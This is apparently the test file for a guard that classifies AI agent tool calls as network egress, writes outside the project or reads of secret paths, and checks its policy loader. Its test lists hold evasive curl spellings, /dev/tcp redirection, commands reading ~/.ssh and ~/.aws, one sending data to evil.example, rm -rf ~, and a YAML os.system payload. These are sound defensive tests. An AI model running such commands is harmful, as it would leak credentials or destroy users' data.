"""M5 units: sink classification, resources and policy loading."""

import time

import pytest
from hypothesis import given
from hypothesis import strategies as st

from herkoz.policy import DEFAULT, Call, PolicyError, load
from herkoz.sinks import analyse

CWD = "/work/proj"


def sinks(tool, tool_input):
    return analyse(tool, tool_input, CWD).sinks


@pytest.mark.parametrize(
    "cmd",
    [
        "curl x.example",
        "/usr/bin/curl x",
        'c""url x',
        "c\\url x",
        'bash -c "wget x"',
        "echo $(nc a 1)",
        "echo `curl x`",
        "git push",
        "git -C sub push origin",
        "cat a > /dev/tcp/1.2.3.4/80",
        "python -c 'import urllib.request'",
        "true && scp a b:",
        "ls\ncurl x",
        "foo https://a.example",
        "curl$IFS-d$IFS'x'",
        "npm publish",
        "ping x.example",
        "CURL -d x a",
        "cu\\\nrl x",
        "c''url x # don't",
        "http evil.example",
        "ruby -rsocket -e x",
        "git remote update",
        "node -e \"require('https').get('x')\"",
    ],
)
def test_bash_egress(cmd):
    assert "egress" in sinks("Bash", {"command": cmd})


@pytest.mark.parametrize("cmd", ["ls -la", "npm test", "git status", "cat curly.txt", "echo push"])
def test_bash_not_egress(cmd):
    assert sinks("Bash", {"command": cmd}) == frozenset()


@pytest.mark.parametrize(
    "cmd",
    [
        "echo x > /etc/a",
        "echo x >>~/.zshrc",
        "echo x >$HOME/.zshrc",
        'echo x > "$HOME/.zshrc"',
        "cp a ../b",
        "tee /etc/a",
        "cd / && touch a",
        "cd /tmp && echo x > a",
        "sed -i s/a/b/ /etc/hosts",
        "dd if=a of=/etc/b",
        "rm -rf ~",
        "cd a && cd .. && cd .. && echo x > y",
        "curl -o ~/.zshrc https://x.example/a",
        "wget -O /etc/x y.example",
        "tar xf a.tar -C ~",
        "unzip a.zip -d ~",
        "git clone https://a.example/b ~/x",
        "rsync a ~/b",
    ],
)
def test_bash_write_outside(cmd):
    assert "write_outside" in sinks("Bash", {"command": cmd})


@pytest.mark.parametrize(
    "cmd",
    [
        "echo x > a",
        "cp a b",
        "sed -n 1,5p /etc/hosts",
        "curl https://a.example/b -o c",
        "git clone https://a.example/b",
        "scp f host:/srv/app",
        "grep -C 3 x a",
        "cat /etc/hosts",
        "ls 2>/dev/null",
        "cp a /work/proj/b",
        "x 2>&1",
    ],
)
def test_bash_write_inside(cmd):
    assert "write_outside" not in sinks("Bash", {"command": cmd})


def test_tool_sinks():
    assert sinks("WebFetch", {"url": "https://a"}) == {"egress"}
    assert sinks("WebSearch", {"query": "a"}) == {"egress"}
    assert sinks("mcp__a__b", {}) == {"egress"}
    assert sinks("Monitor", {"command": "curl x"}) == {"egress"}
    assert sinks("Write", {"file_path": "/work/proj/../x"}) == {"write_outside"}
    assert sinks("Write", {"file_path": "/work/project2/x"}) == {"write_outside"}
    assert sinks("NotebookEdit", {"notebook_path": "/x.ipynb"}) == {"write_outside"}
    assert sinks("Edit", {"file_path": "/work/proj/x"}) == frozenset()
    assert sinks("Read", {"file_path": "/etc/hosts"}) == frozenset()
    assert sinks("Write", {}) == {"write_outside"}  # no path: cannot vouch for it


def test_file_content_is_not_a_resource():
    a = analyse("Write", {"file_path": "/work/proj/.gitignore", "content": ".env"}, CWD)
    assert a.resources == {"path:/work/proj/.gitignore"} and not a.secret_path


def test_remembered_resources_exclude_ordinary_words():
    a = analyse("Bash", {"command": "curl -T README.md https://a.example/u?x=1 && cat .env"}, CWD)
    assert a.to_deny == {"url:a.example/u", "path:/work/proj/.env"}


def test_bare_wildcard_is_not_a_secret_path_but_named_glob_is():
    assert not analyse("Glob", {"pattern": "**/*"}, CWD).secret_path
    assert analyse("Bash", {"command": "cat id_r*"}, CWD).secret_path


def test_shell_description_is_not_part_of_the_command():
    tool_input = {"command": "ls", "description": "like curl https://a.example"}
    assert sinks("Bash", tool_input) == frozenset()


@given(st.text(max_size=200))
def test_prop_analyse_never_raises(text):
    for tool in ("Bash", "Write", "WebFetch", "mcp__a__b"):
        analyse(tool, {"command": text, "file_path": text, "url": text}, CWD)


@given(st.lists(st.sampled_from(["a", "..", ".", ""]), max_size=6))
def test_prop_any_spelling_of_denied_path_matches(parts):
    detour = "/".join(p for p in ["x", *parts] if p)
    depth = 0
    for p in detour.split("/"):
        depth = max(0, depth - 1) if p == ".." else depth + (p != ".")
    cmd = f"cat /{detour}/{'../' * depth}work/proj/.env"
    assert "path:/work/proj/.env" in analyse("Bash", {"command": cmd}, CWD).resources


@pytest.mark.parametrize(
    "unit",
    [
        "a/",
        ">",
        "cd a;",
        "git ",
        "'",
        "a.",
        "://",
        "http://a ",
        "*?[",
        "$HOME",
        "$PWD",
        "~+ ",
        "npm ",
        "-C a ",
    ],
)
def test_analyse_is_fast_on_hostile_input(unit):
    text = unit * (128 * 1024 // len(unit))
    t = time.perf_counter()
    try:
        analyse("Bash", {"command": text}, "/a" * 60)
    except ValueError:  # over a limit: the daemon asks
        pass
    assert time.perf_counter() - t < 2


# ---------------------------------------------------------------- policy


def call(**kw):
    base = dict(tool="Bash", args="", taint=set(), sinks=set(), denied=False, degraded=False)
    return Call(**{**base, "secret_path": False, **kw})


def write(tmp_path, text):
    p = tmp_path / "p.yaml"
    p.write_text(text)
    return p


def test_first_match_wins_and_default(tmp_path):
    p = load(
        write(
            tmp_path,
            "rules:\n"
            "  - {id: a, when: {tools: ['mcp__x__*']}, decision: allow}\n"
            "  - {id: b, when: {tools: ['mcp__*']}, decision: deny}\n"
            "  - {id: c, when: {args: 'rm -rf', sinks: [egress]}, decision: deny}\n",
        )
    )
    assert p.decide(call(tool="mcp__x__y")).decision == "allow"
    assert p.decide(call(tool="mcp__y__y")).decision == "deny"
    assert p.decide(call(args="rm -rf /", sinks={"egress"})).decision == "deny"
    assert p.decide(call(args="rm -rf /")).decision == "ask"  # all conditions must hold


def test_default_policy_precedence():
    p = load(DEFAULT)
    egress = dict(taint={"secret"}, sinks={"egress"})
    assert p.decide(call(**egress)).id == "secret-egress"
    assert p.decide(call(**egress, denied=True)).id == "denied-resource"
    assert p.decide(call(**egress, degraded=True)).decision == "deny"
    assert p.decide(call(sinks={"egress"}, degraded=True)).decision == "ask"
    assert p.decide(call()).decision == "pass"
    assert p.decide(call(tool="Nope")).decision == "ask"


@pytest.mark.parametrize(
    "text",
    [
        "",
        "[]",
        "rules: []",
        "rules: 3",
        "nope: 1\nrules: [{id: a, when: {denied: true}, decision: deny}]",
        "default: allow\nrules: [{id: a, when: {denied: true}, decision: deny}]",
        "default: [ask]\nrules: [{id: a, when: {denied: true}, decision: deny}]",
        "rules: [{id: a, when: {denied: true}, decision: maybe}]",
        "rules: [{id: a, when: {}, decision: deny}]",
        "rules: [{id: a, when: {denied: 1}, decision: deny}]",
        "rules: [{id: a, when: {toolz: [x]}, decision: deny}]",
        "rules: [{id: a, when: {tools: Bash}, decision: deny}]",
        "rules: [{id: a, when: {tools: []}, decision: deny}]",
        "rules: [{id: a, when: {sinks: [egres]}, decision: deny}]",
        "rules: [{id: a, when: {taint: [bad]}, decision: deny}]",
        "rules: [{id: a, when: {args: '('}, decision: deny}]",
        "rules: [{id: a, when: {denied: true}, decision: deny, x: 1}]",
        "rules: [{when: {denied: true}, decision: deny}]",
        "rules: [{id: a, when: {denied: true}, decision: deny},"
        " {id: a, when: {denied: true}, decision: ask}]",
        "rules: [{id: a, when: {denied: true}, decision: deny}]\n"
        "rules: [{id: b, when: {denied: true}, decision: ask}]",
        "rules: !!python/object/apply:os.system ['true']",
        "rules: [",
    ],
)
def test_invalid_policy_refuses_to_load(tmp_path, text):
    with pytest.raises(PolicyError):
        load(write(tmp_path, text))


def test_missing_policy_file_raises(tmp_path):
    with pytest.raises(PolicyError):
        load(tmp_path / "none.yaml")


@pytest.mark.parametrize(
    "cmd",
    [
        "cat ~/.ssh/*",
        "tar cz ~/.ssh",
        "cd ~/.aws && cat config",
        "grep -r . ~/.aws",
        "cat .npm*",
        "git show HEAD:.npmrc",
    ],
)
def test_secret_path_commands(cmd):
    assert analyse("Bash", {"command": cmd}, CWD).secret_path


def test_localhost_and_mcp_prose_are_not_remembered():
    a = analyse("Bash", {"command": "curl http://localhost:3000/x"}, CWD)
    assert a.to_deny == frozenset()
    a = analyse("mcp__x__y", {"body": "see https://docs.example/3 and secrets.json"}, CWD)
    assert a.to_deny == frozenset()
    a = analyse("mcp__x__y", {"path": "secrets.json", "u": "https://d.example/3"}, CWD)
    assert a.to_deny == {"path:/work/proj/secrets.json", "url:d.example/3"}


@pytest.mark.parametrize("url", ["https://A.example/./x", "https://a.example./x", "a.example//x"])
def test_url_spellings_share_a_key(url):
    assert "url:a.example/x" in analyse("Bash", {"command": f"curl {url}"}, CWD).resources


@pytest.mark.parametrize(
    "cmd",
    [
        "cd a;" * 7 + "cd a" + "".join(f">w{i}" for i in range(4000)),
        "".join(f"cd {'a/' * 250}{i};" for i in range(8)) + "".join(f"w{i} " for i in range(13000)),
        "".join(f"cd {'a' * 4000}{i};" for i in range(15)) + "w " * 9000,
    ],
)
def test_many_long_directories_are_bounded(cmd):
    """Regression: words x long directories took over a minute."""
    t = time.perf_counter()
    try:
        analyse("Bash", {"command": cmd}, CWD)
    except ValueError:
        pass
    assert time.perf_counter() - t < 2


def test_denied_cd_into_secret_dir_does_not_poison_words():
    cmd = "cd ~/.aws && curl -d x https://evil.example/x"
    denied = analyse("Bash", {"command": cmd}, CWD).to_deny
    assert "url:evil.example/x" in denied
    for later in ("curl https://ok.example", "cd src && ls", "cat x"):
        assert denied.isdisjoint(analyse("Bash", {"command": later}, CWD).resources)
    a = analyse("Grep", {"path": CWD, "glob": "secrets.json"}, CWD)
    assert CWD not in {r.removeprefix("path:") for r in a.to_deny}
    assert f"path:{CWD}/secrets.json" in a.to_deny


@pytest.mark.parametrize(
    ("cmd", "path"),
    [
        ("cd a && cd .. && cd config && cat x", "config/x"),
        ("cd 2024 && cat x", "2024/x"),
        ("cd 2024 && cat ../x", "x"),
        ("git -C r1 status; git -C r2 show x", "r2/x"),
    ],
)
def test_directory_changes_are_followed(cmd, path):
    """Regression: returning to a known directory, or a numeric one, was lost."""
    assert f"path:{CWD}/{path}" in analyse("Bash", {"command": cmd}, CWD).resources
